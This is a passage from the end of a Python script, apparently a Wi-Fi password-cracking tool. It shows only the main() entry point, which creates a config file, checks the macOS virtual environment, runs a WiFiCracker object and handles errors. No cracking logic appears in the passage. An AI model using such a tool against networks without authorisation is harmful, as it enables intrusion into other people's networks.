            return 0
        else:
            print(f"Failed to create configuration file at: {args.create_config}")
            return 1

    if args.batch is None and args.resume is None and not args.offline and not args.recapture and not args.dry_run:
        check_macos_venv_issue()
    
    try:
        cracker = WiFiCracker(args)
        return cracker.run()
    except KeyboardInterrupt:
        print("\nOperation canceled by user.")
        return 1
    except Exception as e:
        print(f"Unhandled error: {e}")
        if hasattr(args, 'verbose') and args.verbose:
            import traceback
            traceback.print_exc()
        return 1


if __name__ == "__main__":
    sys.exit(main())
